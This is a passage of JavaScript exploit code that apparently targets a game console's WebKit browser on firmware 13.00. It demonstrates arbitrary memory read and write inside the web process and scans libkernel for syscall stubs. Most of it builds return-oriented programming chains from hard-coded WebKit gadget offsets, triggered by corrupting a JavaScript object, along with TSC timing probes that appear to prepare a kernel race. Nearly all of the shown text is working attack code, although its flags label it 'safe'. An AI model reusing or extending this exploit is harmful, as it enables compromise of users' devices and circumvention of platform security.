&& ((libkernelBase.low & 0x3fff) === 0);
const seen = {};
let stubCount = 0, stubMin = 0x7fffffff, stubMax = -1;
let stub679 = null;
const span = off.k_scan_stage1 || 0x40000;
for (let o = 0; o < span; o += 16) {
const v = p.read8(libkernelBase.add32(o));
if ((v.low & 0x00ffffff) !== 0xc0c748 || (v.hi >>> 24) !== 0x49)
continue;
const nr = ((v.low >>> 24) | ((v.hi & 0x00ffffff) << 8)) >>> 0;
if (nr >= 0x1000) continue;
if (!seen[nr]) {
seen[nr] = true;
stubCount++;
if (nr < stubMin) stubMin = nr;
if (nr > stubMax) stubMax = nr;
}
if (nr === 679) stub679 = libkernelBase.add32(o).toString();
}
const ok = readBack === readMarker
&& writeBack === writeMarker
&& restored
&& proofPid > 0
&& proofPid === pid
&& basesAligned;
const out = {
proof: "H1-WEBPROCESS-USERLAND",
firmware: fwKey,
pid: proofPid,
uid: proofUid,
arbitraryReadCanary: "0x" + readBack.toString(16),
arbitraryWriteCanary: "0x" + writeBack.toString(16),
writeRestored: restored,
webkitBase: webkitBase.toString(),
libkernelBase: libkernelBase.toString(),
moduleBasesAligned0x4000: basesAligned,
libkernelFirstQword: imageHead.toString(),
syscallStubCount: stubCount,
syscallStubMin: stubMin,
syscallStubMax: stubMax,
syscall679Stub: stub679,
syscall679Verdict: stub679
? "genuine WebProcess stub present"
: "absent from WebProcess; scRaw is intentionally not attempted",
kernelWorkAttempted: false,
passed: ok
};
mark("H1-WEBPROCESS-PROOF", JSON.stringify(out));
check("h1-webprocess-userland-arw-and-native-call", ok,
"pid=" + proofPid + " uid=" + proofUid
+ " stubs=" + stubCount + " max=" + stubMax);
return out;
}
if (params.get("h1auto") === "1") {
const autoProof = h1Proof();
mark("H1-AUTO-DONE", "passed=" + autoProof.passed
+ " fw=" + autoProof.firmware + " pid=" + autoProof.pid
+ " uid=" + autoProof.uid);
mark("PROOF-SUMMARY-FINAL", "pass=" + passCount + " fail=" + failCount);
state(autoProof.passed
? "WebProcess userland proof complete"
: "WebProcess proof failed - keep the log", autoProof.passed ? "ok" : "bad");
return;
}
if (params.get("repl") === "1") {
const xhr = function (m, path, body) {
return new Promise(function (res) {
const x = new XMLHttpRequest();
x.open(m, path, true);
x.onreadystatechange = function () { if (x.readyState === 4) res({ s: x.status, t: x.responseText }); };
x.onerror = function () { res({ s: 0, t: "" }); };
if (body != null) { x.setRequestHeader("Content-Type", "text/plain"); x.send(String(body)); } else x.send();
});
};
const ser = function (v) {
try {
if (v == null) return String(v);
if (typeof v === "object" && "hi" in v && "low" in v) return "i64:" + (v.hi >>> 0).toString(16) + "_" + (v.low >>> 0).toString(16);
if (typeof v === "object" && "i32" in v && "lo" in v) return "sc i32=" + v.i32 + " lo=" + (v.lo >>> 0).toString(16) + " hi=" + ((v.hi || 0) >>> 0).toString(16);
if (typeof v === "object" && v.addr) return "buf@" + v.addr;
return JSON.stringify(v);
} catch (e) { return "SER-ERR:" + (e && e.message ? e.message : e); }
};
let dfd = -1;
const dceopen = function () { const pb = alloc(0x20); const s = "/dev/dce"; pb.u8.fill(0); for (let i = 0; i < s.length; i++) pb.u8[i] = s.charCodeAt(i) & 0xff; dfd = sc(SYS.open, pb.addr, 2, 0).i32; return dfd; };
const dceop = function (o, id) { const d = alloc(0x58); d.dv.setUint32(0, o >>> 0, true); d.dv.setUint32(4, id >>> 0, true); return sc(SYS.ioctl, dfd, 0xC0588212, d.addr).i32; };
const r8 = function (a) { return p.read8(typeof a === "number" ? new int64(a >>> 0, 0) : a); };
const r4 = function (a) { return p.read4(typeof a === "number" ? new int64(a >>> 0, 0) : a); };
const hrtMaskProof = function () {
const mask = alloc(0x10);
mask.u8.fill(0);
const rc = sc(SYS.sigprocmask, 0, 0, mask.addr).i32;
const word0 = mask.dv.getUint32(0, true) >>> 0;
return {
passed: rc === 0,
rc: rc,
mask0: "0x" + word0.toString(16),
sigalrmBlocked: !!(word0 & 0x2000)
};
};
const hrtSignalBlockProof = function () {
const SIG_SETMASK = 3;
const before = alloc(0x10), saved = alloc(0x10);
const full = alloc(0x10);
const expected = alloc(0x10), blocked = alloc(0x10);
const restored = alloc(0x10);
const all = [before, saved, full, expected, blocked, restored];
for (let i = 0; i < all.length; i++) all[i].u8.fill(0);
full.u8.fill(0xff); expected.u8.fill(0xff);
expected.u8[1] &= 0xfe;
expected.u8[2] &= 0xfe;
const invoke = function (fn) {
try {
return { returned: true, rc: fn() | 0 };
} catch (e) {
return { returned: false, rc: -999,
error: (e && e.message) ? e.message : String(e) };
}
};
const equal = function (a, b) {
try {
for (let i = 0; i < 16; i++)
if (a.u8[i] !== b.u8[i]) return false;
return true;
} catch (_) { return false; }
};
const hex = function (a) {
try {
let s = "";
for (let i = 0; i < 16; i++)
s += (a.u8[i] < 16 ? "0" : "")
+ a.u8[i].toString(16);
return s;
} catch (_) { return "<unreadable>"; }
};
const readMask = function (dst) {
dst.u8.fill(0);
return invoke(function () {
return sc(SYS.sigprocmask, 0, 0, dst.addr).i32;
});
};
const setMask = function (src) {
return invoke(function () {
return sc(SYS.sigprocmask, SIG_SETMASK,
src.addr, 0).i32;
});
};
let beforeRead = null, set = null, blockedRead = null;
let restore = null, restoreRetry = null, restoredRead = null;
let innerError = null;
try {
beforeRead = readMask(before);
if (beforeRead.rc === 0) {
set = invoke(function () {
return sc(SYS.sigprocmask, SIG_SETMASK,
full.addr, saved.addr).i32;
});
if (set.rc === 0) blockedRead = readMask(blocked);
}
} catch (e) {
innerError = (e && e.message) ? e.message : String(e);
} finally {
if (beforeRead && beforeRead.rc === 0) {
const restoreSource = set && set.rc === 0 ? saved : before;
restore = setMask(restoreSource);
restoredRead = readMask(restored);
if (restore.rc !== 0
|| restoredRead.rc !== 0
|| !equal(restored, restoreSource)) {
restoreRetry = setMask(restoreSource);
restoredRead = readMask(restored);
}
}
}
const expectedBlocked = !!blockedRead && blockedRead.rc === 0
&& equal(blocked, expected);
const restoreCallSucceeded = !!restore && (restore.rc === 0
|| (!!restoreRetry && restoreRetry.rc === 0));
const restoreSource = set && set.rc === 0 ? saved : before;
const restorationVerified = !!beforeRead && beforeRead.rc === 0
&& restoreCallSucceeded
&& !!restoredRead
&& restoredRead.rc === 0
&& equal(restored, restoreSource);
let stage = null;
if (!beforeRead || beforeRead.rc !== 0) stage = "read-before";
else if (!restorationVerified) stage = "restore";
else if (!set || set.rc !== 0) stage = "set";
else if (!expectedBlocked) stage = "verify-blocked";
else if (innerError) stage = "exception";
return {
proof: "HRT-SIGNAL-BLOCK-SAFE", firmware: key,
destructiveWorkAttempted: false,
passed: !stage, stage: stage,
before: hex(before), beforeRead: beforeRead,
saved: hex(saved), requested: hex(full),
expectedBlocked: hex(expected), observedBlocked: hex(blocked),
set: set, blockedRead: blockedRead,
restore: restore, restoreRetry: restoreRetry,
restoredRead: restoredRead,
restorationVerified: restorationVerified,
restored: hex(restored), innerError: innerError
};
};
const hrtClockProof = function () {
const CLOCK_MONOTONIC = 4, N = 64;
const ts = alloc(0x10);
const errorFn = libkernelBase.add32(off.k__error);
const getErrno = function () {
const ep = callAddr(errorFn);
return p.read4(new int64(ep.lo, ep.hi)) | 0;
};
const sample = function () {
ts.u8.fill(0);
const rc = sc(SYS.clock_gettime, CLOCK_MONOTONIC, ts.addr).i32;
if (rc !== 0) return { ok: false, rc: rc, errno: getErrno() };
const secLo = ts.dv.getUint32(0, true) >>> 0;
const secHi = ts.dv.getInt32(4, true);
const nsec = ts.dv.getUint32(8, true) >>> 0;
if (secHi < 0 || nsec >= 1000000000)
return { ok: false, rc: 0, errno: 0,
error: "invalid-timespec" };
return { ok: true,
ns: (secHi * 4294967296 + secLo) * 1000000000 + nsec };
};
const d = [];
let prev = sample();
if (!prev.ok)
return { proof: "HRT-CLOCK-SAFE", passed: false,
stage: "first-sample", detail: prev };
for (let i = 0; i < N; i++) {
const cur = sample();
if (!cur.ok)
return { proof: "HRT-CLOCK-SAFE", passed: false,
stage: "sample-" + i, detail: cur };
const delta = cur.ns - prev.ns;
if (!(delta >= 0))
return { proof: "HRT-CLOCK-SAFE", passed: false,
stage: "non-monotonic", index: i,
deltaNs: delta };
d.push(delta);
prev = cur;
}
d.sort(function (a, b) { return a - b; });
const min = d[0], p50 = d[(N / 2) | 0];
const p90 = d[Math.floor(N * 0.90)], max = d[N - 1];
return {
proof: "HRT-CLOCK-SAFE", firmware: key,
destructiveWorkAttempted: false, passed: true,
samples: N, minNs: min, p50Ns: p50,
p90Ns: p90, maxNs: max,
aimingSuitable400us: p90 < 100000
};
};
const hrtTscDeadlineProof = function (mode) {
const HANDOFF_MODE = "userland-memcmp-handoff";
const SERIALIZED_MODE = "serialized-cpuid";
const handoffMode = mode === HANDOFF_MODE;
const serializedMode = mode === SERIALIZED_MODE;
const PROOF = serializedMode
? "HRT-SERIALIZED-TSC-SAFE"
: (handoffMode ? "HRT-TSC-HANDOFF-SAFE"
: "HRT-TSC-DEADLINE-SAFE");
const CLOCK_MONOTONIC = 4;
const HARD_CAP = 8192;
const TSC_SEQUENCE_QWORDS = serializedMode ? 6 : 1;
const LOOP_RDI_RESTORE_QWORDS = serializedMode ? 2 : 0;
const CHECK_QWORDS = 12 + TSC_SEQUENCE_QWORDS
+ LOOP_RDI_RESTORE_QWORDS;
const LOWER_CYCLES = 0x00020000;
const UPPER_SLACK_CYCLES = 0x00800000;
const CAP_FUTURE_CYCLES = 0xffffffff;
const REACHED_MARKER = 0x52454143;
const ABORT_MARKER = 0x41425254;
const CAP_MARKER = 0x43415021;
const ACTION_BYTES = 64;
const ACTION_RC_SENTINEL = 0x6f17a2c5;
const RECORD_CANARY0 = 0x6d8c2a41;
const RECORD_CANARY1 = 0x17e4b395;
const TAIL_CANARY0 = 0xa17ec04d;
const TAIL_CANARY1 = 0x59b3d26f;
const result = {
proof: PROOF, firmware: key, passed: false,
destructiveWorkAttempted: false,
kernelWorkAttempted: false,
kernelExploitWorkAttempted: false,
benignKernelEntryUsed: true,
kernelWorkMeaning:
"no-kernel-exploit-state; clock_gettime-only",
kernelMemorySafetyRaceAttempted: false,
kernelTimingInterleavingMeasured: true,
kernelWriteAttempted: false,
hrtObjectCreated: false, signalUsed: false,
schedulingMutated: false, jitUsed: false,
noHrtObject: true, noSignal: true,
noSchedulingChange: true, noJit: true,
noKernelRace: true, bounded: true,
forcedAbortBeforeExternalAction: true,
handoffMode: handoffMode,
externalAction: handoffMode ? {
kind: "signature-gated-userland-memcmp",
bytes: ACTION_BYTES,
kernelEntry: false,
firstCalledTargetAfterUpperGate: true,
markerWrittenOnlyAfterReturn: true
} : null,
syscallsUsed: ["clock_gettime"],
syscallPolicy: "clock_gettime-only",
hardCap: HARD_CAP, checkQwords: CHECK_QWORDS,
singleUseDispatchSlots: true,
serializedTsc: serializedMode,
serialization: serializedMode ? {
method: "CPUID-leaf0-then-RDTSC",
cpuidModule: "WebKit", cpuidRva: "0x4af150",
rdtscModule: "libkernel", rdtscRva: "0x5190",
cpuidSignatureMatched: false,
rdtscSignatureMatched: false,
cpuidLeaf: 0, cpuidSubleaf: 0,
cpuidConsumesStackQword: false,
calleeSavedRbxPreservedByHelper: true,
singleUseCpuidSlots: true,
loopRecordBaseRestored: false,
allRdtscSitesSerialized: false,
allExecutedSamplesSerialized: false,
plannedRdtscSites: 0,
executedSamples: 0
} : null,
readyForRisk: false, gates: [], cases: null,
stage: null, error: null
};
const reject = function (stage, detail) {
result.stage = stage;
if (detail !== undefined) result.error = detail;
return result;
};
if (mode !== undefined && !handoffMode && !serializedMode)
return reject("unsupported-mode", String(mode));
if (key !== "13.00") return reject("fw13.00-only");
const wk = function (rva) { return g(rva); };
const lk = function (rva) {
return libkernelBase.add32(rva);
};
const gateSpecs = [
{ name: "POP_RAX_RET", module: "WebKit", rva: 0x10504,
addr: wk(0x10504), bind: "POP_RAX_RET",
bytes: [0x58,0xc3] },
{ name: "POP_RCX_RET", module: "WebKit", rva: 0x1bade,
addr: wk(0x1bade), bind: "POP_RCX_RET",
bytes: [0x59,0xc3] },
{ name: "POP_RDX_RET", module: "WebKit", rva: 0x12c5ba,
addr: wk(0x12c5ba), bind: "POP_RDX_RET",
bytes: [0x5a,0xc3] },
{ name: "POP_RDI_RET", module: "WebKit", rva: 0x5c480,
addr: wk(0x5c480), bind: "POP_RDI_RET",
bytes: [0x5f,0xc3] },
{ name: "POP_RSP_RET", module: "WebKit", rva: 0x6f017,
addr: wk(0x6f017), bytes: [0x5c,0xc3] },
{ name: "MOV_PTR_RDI_RAX_RET", module: "WebKit",
rva: 0x548b, addr: wk(0x548b),
bind: "MOV_RDI_RAX_RET",
bytes: [0x48,0x89,0x07,0xc3] },
{ name: "LEAVE_RET", module: "WebKit", rva: 0x182f7,
addr: wk(0x182f7), bind: "LEAVE_RET",
bytes: [0xc9,0xc3] },
{ name: "ADD_RAX_RCX_RET", module: "WebKit",
rva: 0x80f67, addr: wk(0x80f67),
bytes: [0x48,0x01,0xc8,0xc3] },
{ name: "SUB_RAX_PTR_RDI_10_RET", module: "WebKit",
rva: 0x1242534, addr: wk(0x1242534),
bytes: [0x48,0x2b,0x47,0x10,0xc3] },
{ name: "CMOVB_RAX_RCX_RET", module: "WebKit",
rva: 0x4cfa37, addr: wk(0x4cfa37),
bytes: [0x48,0x0f,0x42,0xc1,0xc3] },
{ name: "PUSH_RAX_RET", module: "WebKit",
rva: 0x58dd3, addr: wk(0x58dd3),
bytes: [0x50,0xc3] },
{ name: "DEC_DWORD_PTR_RAX_RET", module: "WebKit",
rva: 0x2a6093, addr: wk(0x2a6093),
bytes: [0xff,0x08,0xc3] },
{ name: "PAUSE_SAFE_RET", module: "WebKit",
rva: 0x144880b, addr: wk(0x144880b),
bytes: [0xf3,0x90,0x90,0x90,0x90,0xb0,0x01,0xc3] },
{ name: "PIVOT_G0", module: "WebKit",
rva: off.wk_MOV_RDI_RSI_30_CALL,
addr: wk(off.wk_MOV_RDI_RSI_30_CALL), bind: "G0",
bytes: [0x48,0x8b,0x7e,0x30,0x48,0x8b,0x07,0xff,0x10] },
{ name: "PIVOT_G1", module: "WebKit",
rva: off.wk_POP_RAX_MOV_RAX_JMP_18,
addr: wk(off.wk_POP_RAX_MOV_RAX_JMP_18), bind: "G1",
bytes: [0x58,0x48,0x8b,0x07,0xff,0x60,0x18] },
{ name: "PIVOT_G2", module: "WebKit",
rva: off.wk_PUSH_RBP_MOV_RBP_RSP_10,
addr: wk(off.wk_PUSH_RBP_MOV_RBP_RSP_10), bind: "G2",
bytes: [0x55,0x48,0x89,0xe5,0x48,0x8b,0x07,0xff,0x50,0x10] },
{ name: "PIVOT_G3", module: "WebKit",
rva: off.wk_MOV_RDI_RAX_8_CALL_20,
addr: wk(off.wk_MOV_RDI_RAX_8_CALL_20), bind: "G3",
bytes: [0x48,0x8b,0x78,0x08,0x48,0x8b,0x07,0xff,0x50,0x20] },
{ name: "PIVOT_G4", module: "WebKit",
rva: off.wk_MOV_RDX_RAX_18_CALL_10,
addr: wk(off.wk_MOV_RDX_RAX_18_CALL_10), bind: "G4",
bytes: [0x48,0x8b,0x50,off.pivot_view_sp,
0x48,0x8b,0x07,0xff,0x50,0x10] },
{ name: "PIVOT_G5", module: "WebKit",
rva: off.wk_PUSH_RDX_POP_RSP_RET,
addr: wk(off.wk_PUSH_RDX_POP_RSP_RET), bind: "G5",
bytes: [0x52,0x5c,0xc3] }
];
if (handoffMode || serializedMode) gateSpecs.push({
name: "POP_RSI_RET", module: "WebKit",
rva: off.wk_POP_RSI_RET,
addr: wk(off.wk_POP_RSI_RET), bind: "POP_RSI_RET",
bytes: [0x5e,0xc3]
});
if (serializedMode) gateSpecs.push({
name: "CPUID_WEBKIT_SERIALIZER", module: "WebKit",
rva: 0x4af150, addr: wk(0x4af150),
bytes: [0x53,0x89,0xf1,0x89,0xf8,0x0f,0xa2,0x89,
0xc9,0x48,0xc1,0xe2,0x20,0x48,0xc1,0xe3,
0x20,0x89,0xc0,0x48,0x09,0xca,0x48,0x09,
0xd8,0x5b,0xc3]
});
gateSpecs.push({
name: "RDTSC13", module: "libkernel", rva: 0x5190,
addr: lk(0x5190),
bytes: [0x0f,0x31,0x89,0xc0,0x48,0xc1,0xe2,0x20,
0x48,0x09,0xd0,0xc3]
});
const clockRva = stubRva.get(SYS.clock_gettime);
if (clockRva === undefined || !stubAddr.get(SYS.clock_gettime))
return reject("clock_gettime-stub-missing");
gateSpecs.push({
name: "CLOCK_GETTIME_STUB", module: "libkernel",
rva: clockRva, addr: stubAddr.get(SYS.clock_gettime),
bytes: [0x48,0xc7,0xc0,0xe8,0x00,0x00,0x00,
0x49,0x89,0xca,0x0f,0x05,0x72,0x01,0xc3]
});
let allGates = true;
for (let i = 0; i < gateSpecs.length; i++) {
const s = gateSpecs[i], got = [];
let readOk = true, readError = null;
try {
for (let j = 0; j < s.bytes.length; j++)
got.push(p.read1(s.addr.add32(j)) & 0xff);
} catch (e) {
readOk = false;
readError = (e && e.message) ? e.message : String(e);
}
let bytesOk = readOk && got.length === s.bytes.length;
for (let j = 0; bytesOk && j < s.bytes.length; j++)
bytesOk = got[j] === s.bytes[j];
const bindingOk = !s.bind
|| (!!G[s.bind] && sameI64(G[s.bind], s.addr));
const matched = bytesOk && bindingOk;
allGates = allGates && matched;
if (serializedMode
&& s.name === "CPUID_WEBKIT_SERIALIZER")
result.serialization.cpuidSignatureMatched = matched;
if (serializedMode && s.name === "RDTSC13")
result.serialization.rdtscSignatureMatched = matched;
result.gates.push({ name: s.name, module: s.module,
rva: "0x" + (s.rva >>> 0).toString(16),
expected: hexBytes(s.bytes), got: hexBytes(got),
bindingMatched: bindingOk, matched: matched,
error: readError });
}
if (!allGates) return reject("runtime-byte-gate");
const handoffTarget = handoffMode
? hrtVerifiedMemcmpTarget() : null;
if (handoffMode && !handoffTarget)
return reject("userland-memcmp-signature");
const T = {
popRax: wk(0x10504), popRcx: wk(0x1bade),
popRdx: wk(0x12c5ba), popRdi: wk(0x5c480),
popRsp: wk(0x6f017), store: wk(0x548b),
leave: wk(0x182f7), add: wk(0x80f67),
sub: wk(0x1242534), cmovb: wk(0x4cfa37),
pushRax: wk(0x58dd3), dec: wk(0x2a6093),
pause: wk(0x144880b), rdtsc: lk(0x5190),
popRsi: serializedMode
? wk(off.wk_POP_RSI_RET) : null,
cpuid: serializedMode ? wk(0x4af150) : null
};
const appendTscSample = function (insts) {
if (serializedMode)
insts.push(T.popRdi, 0, T.popRsi, 0, T.cpuid);
insts.push(T.rdtsc);
};
const sameStackAddr = function (v, addr) {
return !!addr && typeof v !== "number" && !!v
&& typeof v.low === "number"
&& typeof v.hi === "number"
&& sameI64(v, addr);
};
const zeroStackQword = function (v) {
return typeof v === "number"
? v === 0
: !!v && (v.low >>> 0) === 0
&& (v.hi >>> 0) === 0;
};
const auditSerializedTsc = function (name, insts,
expectedSites) {
let rdtscSites = 0, cpuidSites = 0, matchedSites = 0;
for (let i = 0; i < insts.length; i++) {
if (sameStackAddr(insts[i], T.cpuid)) cpuidSites++;
if (!sameStackAddr(insts[i], T.rdtsc)) continue;
rdtscSites++;
if (i >= 5
&& sameStackAddr(insts[i - 5], T.popRdi)
&& zeroStackQword(insts[i - 4])
&& sameStackAddr(insts[i - 3], T.popRsi)
&& zeroStackQword(insts[i - 2])
&& sameStackAddr(insts[i - 1], T.cpuid))
matchedSites++;
}
return {
context: name, qwords: insts.length,
expectedSites: expectedSites,
rdtscSites: rdtscSites, cpuidSites: cpuidSites,
matchedSites: matchedSites,
passed: rdtscSites === expectedSites
&& rdtscSites === cpuidSites
&& rdtscSites === matchedSites
};
};
const auditSerializedLoopRdi = function (insts, record) {
const restoreOffset = 4 + TSC_SEQUENCE_QWORDS;
let matched = 0;
for (let i = 0; i < HARD_CAP; i++) {
const at = ENTRY_PREFIX_QWORDS
+ i * CHECK_QWORDS + restoreOffset;
if (sameStackAddr(insts[at], T.popRdi)
&& sameStackAddr(insts[at + 1], record.addr)
&& sameStackAddr(insts[at + 2], T.sub))
matched++;
}
return {
expectedSites: HARD_CAP, matchedSites: matched,
restoreOffset: restoreOffset,
passed: matched === HARD_CAP
};
};
const hex32 = function (v) {
return (v >>> 0).toString(16).padStart(8, "0");
};
const qwordAt = function (b, at) {
const lo = b.dv.getUint32(at, true) >>> 0;
const hi = b.dv.getUint32(at + 4, true) >>> 0;
return { lo: lo, hi: hi,
hex: "0x" + hex32(hi) + hex32(lo) };
};
const qwordFromAddr = function (addr) {
const v = p.read8(addr);
return { lo: v.low >>> 0, hi: v.hi >>> 0,
hex: "0x" + hex32(v.hi) + hex32(v.low) };
};
const u64Cmp = function (a, b) {
if ((a.hi >>> 0) !== (b.hi >>> 0))
return (a.hi >>> 0) < (b.hi >>> 0) ? -1 : 1;
if ((a.lo >>> 0) === (b.lo >>> 0)) return 0;
return (a.lo >>> 0) < (b.lo >>> 0) ? -1 : 1;
};
const u64Delta = function (a, b) {
const alo = a.lo >>> 0, blo = b.lo >>> 0;
const lo = (alo - blo) >>> 0;
const borrow = alo < blo ? 1 : 0;
const hi = ((a.hi >>> 0) - (b.hi >>> 0) - borrow) >>> 0;
if (hi > 0x1fffff) return null;
const n = hi * 0x100000000 + lo;
return Number.isSafeInteger(n) ? n : null;
};
const ctxStart = function (c) {
return p.read8(c.P.add32(off.pivot_view_sp));
};
const clockSample = function (ts) {
ts.u8.fill(0);
const rc = sc(SYS.clock_gettime,
CLOCK_MONOTONIC, ts.addr).i32;
if (rc !== 0) return { ok: false, rc: rc };
const secLo = ts.dv.getUint32(0, true) >>> 0;
const secHi = ts.dv.getInt32(4, true);
const nsec = ts.dv.getUint32(8, true) >>> 0;
if (secHi < 0 || nsec >= 1000000000)
return { ok: false, rc: rc,
error: "invalid-timespec" };
return { ok: true, rc: 0,
ns: (secHi * 0x100000000 + secLo) * 1000000000
+ nsec };
};
const finishStack = function (markerAddr, marker,
endTscAddr) {
const insts = [
T.popRax, marker, T.popRdi, markerAddr, T.store
];
appendTscSample(insts);
insts.push(T.popRdi, endTscAddr, T.store,
T.popRax, JSVALUE_UNDEFINED, T.leave);
return insts;
};
const readyStack = function (record, reachedStart,
abortStart) {
const insts = [];
appendTscSample(insts);
insts.push(
T.popRdi, record.addr.add32(0x20), T.store,
T.popRdi, record.addr.add32(0x08), T.sub,
T.popRax, T.popRsp, T.popRcx, T.popRdx,
T.cmovb, T.pushRax, abortStart,
T.popRsp, reachedStart
);
return { insts: insts,
pushIndex: TSC_SEQUENCE_QWORDS + 11 };
};
const entryStack = function (record, counter, readyStart,
capStart, lowerCycles,
upperSlackCycles) {
const insts = [];
appendTscSample(insts);
insts.push(
T.popRdi, record.addr.add32(0x00), T.store,
T.popRcx, new int64(lowerCycles >>> 0, 0), T.add,
T.popRdi, record.addr.add32(0x10), T.store,
T.popRcx, new int64(upperSlackCycles >>> 0, 0), T.add,
T.popRdi, record.addr.add32(0x18), T.store,
T.popRdi, record.addr
);
for (let i = 0; i < HARD_CAP; i++) {
insts.push(T.popRax, counter.addr, T.dec,
T.pause);
appendTscSample(insts);
if (serializedMode)
insts.push(T.popRdi, record.addr);
insts.push(T.sub,
T.popRax, T.popRsp,
T.popRcx, T.popRdx,
T.cmovb, T.pushRax, readyStart);
}
insts.push(T.popRsp, capStart);
return insts;
};
const ENTRY_PREFIX_QWORDS = 17 + TSC_SEQUENCE_QWORDS;
const CHECK_PUSH_OFFSET = 10 + TSC_SEQUENCE_QWORDS
+ LOOP_RDI_RESTORE_QWORDS;
const ENTRY_QWORDS = ENTRY_PREFIX_QWORDS
+ HARD_CAP * CHECK_QWORDS + 2;
const ENTRY_BYTES = (ENTRY_QWORDS * 8 + 0x3fff) & ~0x3fff;
const entryCtx = makeCtx("hrt-tsc-unrolled", ENTRY_BYTES);
if (!entryCtx) return reject("entry-context-allocation");
result.entryQwords = ENTRY_QWORDS;
result.entryBytes = ENTRY_BYTES;
const triggerPrepared = function (c) {
cellCorrupted = true;
try {
p.write8(mainPivotAddr, c.S);
Math.expm1(mainPivotObj);
} finally {
p.write8(mainPivotAddr, mainSavedCell);
cellCorrupted = false;
}
};
const runCase = function (name, lowerCycles,
upperSlackCycles, expectedPath) {
const record = alloc(0x40), counter = alloc(0x10);
const reachedMarker = alloc(0x10), abortMarker = alloc(0x10);
const capMarker = alloc(0x10), t0 = alloc(0x10);
const t1 = alloc(0x10);
const actionA = handoffMode
? alloc(ACTION_BYTES + 0x10) : null;
const actionB = handoffMode
? alloc(ACTION_BYTES + 0x10) : null;
const actionRc = handoffMode ? alloc(0x10) : null;
const buffers = [record, counter, reachedMarker,
abortMarker, capMarker, t0, t1];
if (handoffMode)
buffers.push(actionA, actionB, actionRc);
for (let i = 0; i < buffers.length; i++)
buffers[i].u8.fill(0);
record.dv.setUint32(0x30, RECORD_CANARY0, true);
record.dv.setUint32(0x34, RECORD_CANARY1, true);
record.dv.setUint32(0x38, TAIL_CANARY0, true);
record.dv.setUint32(0x3c, TAIL_CANARY1, true);
counter.dv.setUint32(0, HARD_CAP, true);
counter.dv.setUint32(4, TAIL_CANARY0, true);
counter.dv.setUint32(8, TAIL_CANARY1, true);
reachedMarker.dv.setUint32(8, TAIL_CANARY0, true);
reachedMarker.dv.setUint32(12, TAIL_CANARY1, true);
abortMarker.dv.setUint32(8, TAIL_CANARY0, true);
abortMarker.dv.setUint32(12, TAIL_CANARY1, true);
capMarker.dv.setUint32(8, TAIL_CANARY0, true);
capMarker.dv.setUint32(12, TAIL_CANARY1, true);
if (handoffMode) {
for (let i = 0; i < ACTION_BYTES; i++) {
const v = (0x31 + i * 73) & 0xff;
actionA.u8[i] = v;
actionB.u8[i] = v;
}
actionA.dv.setUint32(ACTION_BYTES, TAIL_CANARY0, true);
actionA.dv.setUint32(ACTION_BYTES + 4,
TAIL_CANARY1, true);
actionA.dv.setUint32(ACTION_BYTES + 8,
RECORD_CANARY0, true);
actionA.dv.setUint32(ACTION_BYTES + 12,
RECORD_CANARY1, true);
actionB.dv.setUint32(ACTION_BYTES, TAIL_CANARY0, true);
actionB.dv.setUint32(ACTION_BYTES + 4,
TAIL_CANARY1, true);
actionB.dv.setUint32(ACTION_BYTES + 8,
RECORD_CANARY0, true);
actionB.dv.setUint32(ACTION_BYTES + 12,
RECORD_CANARY1, true);
actionRc.dv.setUint32(0, ACTION_RC_SENTINEL, true);
actionRc.dv.setUint32(4,
(ACTION_RC_SENTINEL ^ 0xffffffff) >>> 0, true);
actionRc.dv.setUint32(8, TAIL_CANARY0, true);
actionRc.dv.setUint32(12, TAIL_CANARY1, true);
}
const reachedCtx = makeCtx("hrt-tsc-" + name
+ "-reached", 0x400);
const abortCtx = makeCtx("hrt-tsc-" + name
+ "-abort", 0x400);
const capCtx = makeCtx("hrt-tsc-" + name
+ "-cap", 0x400);
const readyCtx = makeCtx("hrt-tsc-" + name
+ "-ready", 0x400);
if (!reachedCtx || !abortCtx || !capCtx || !readyCtx)
throw new Error("case-context-allocation-" + name);
const endTscAddr = record.addr.add32(0x28);
let reachedTargetIdx = -1;
let reachedInsts;
if (handoffMode) {
reachedInsts = [
T.popRdi, actionA.addr,
G.POP_RSI_RET, actionB.addr,
T.popRdx, ACTION_BYTES,
handoffTarget,
T.popRdi, actionRc.addr, T.store,
T.popRax, REACHED_MARKER,
T.popRdi, reachedMarker.addr, T.store
];
appendTscSample(reachedInsts);
reachedInsts.push(T.popRdi, endTscAddr, T.store,
T.popRax, JSVALUE_UNDEFINED,
T.leave);
reachedTargetIdx = 6;
} else {
reachedInsts = finishStack(reachedMarker.addr,
REACHED_MARKER,
endTscAddr);
}
const abortInsts = finishStack(abortMarker.addr,
ABORT_MARKER,
endTscAddr);
const capInsts = finishStack(capMarker.addr, CAP_MARKER,
endTscAddr);
layout(reachedCtx, reachedInsts, reachedTargetIdx);
layout(abortCtx, abortInsts, -1);
layout(capCtx, capInsts, -1);
const reachedStart = ctxStart(reachedCtx);
const abortStart = ctxStart(abortCtx);
const capStart = ctxStart(capCtx);
const ready = readyStack(record, reachedStart, abortStart);
layout(readyCtx, ready.insts, -1);
const readyStart = ctxStart(readyCtx);
const insts = entryStack(record, counter, readyStart,
capStart, lowerCycles,
upperSlackCycles);
if (insts.length !== ENTRY_QWORDS)
throw new Error("entry-qword-count-" + insts.length);
let serializationAudit = null;
if (serializedMode) {
const audits = [
auditSerializedTsc("entry", insts,
HARD_CAP + 1),
auditSerializedTsc("ready", ready.insts, 1),
auditSerializedTsc("reached", reachedInsts, 1),
auditSerializedTsc("forced-abort", abortInsts, 1),
auditSerializedTsc("cap-abort", capInsts, 1)
];
let planned = 0, matched = 0, allSerialized = true;
for (let i = 0; i < audits.length; i++) {
planned += audits[i].rdtscSites;
matched += audits[i].matchedSites;
allSerialized = allSerialized
&& audits[i].passed;
}
const loopRdiRestore
= auditSerializedLoopRdi(insts, record);
allSerialized = allSerialized
&& loopRdiRestore.passed;
serializationAudit = {
contexts: audits, plannedRdtscSites: planned,
matchedRdtscSites: matched,
allRdtscSitesSerialized: allSerialized,
loopRdiRestore: loopRdiRestore
};
if (!allSerialized)
throw new Error("unserialized-rdtsc-site-" + name);
}
layout(entryCtx, insts, -1);
const entryStart = ctxStart(entryCtx);
const before = clockSample(t0);
if (!before.ok) return { name: name, passed: false,
stage: "clock-before", clockBefore: before };
triggerPrepared(entryCtx);
const after = clockSample(t1);
if (!after.ok) return { name: name, passed: false,
stage: "clock-after", clockBefore: before,
clockAfter: after };
const start = qwordAt(record, 0x00);
const lower = qwordAt(record, 0x10);
const upper = qwordAt(record, 0x18);
const upperSample = qwordAt(record, 0x20);
const end = qwordAt(record, 0x28);
const remaining = counter.dv.getUint32(0, true) >>> 0;
const checksExecuted = HARD_CAP - remaining;
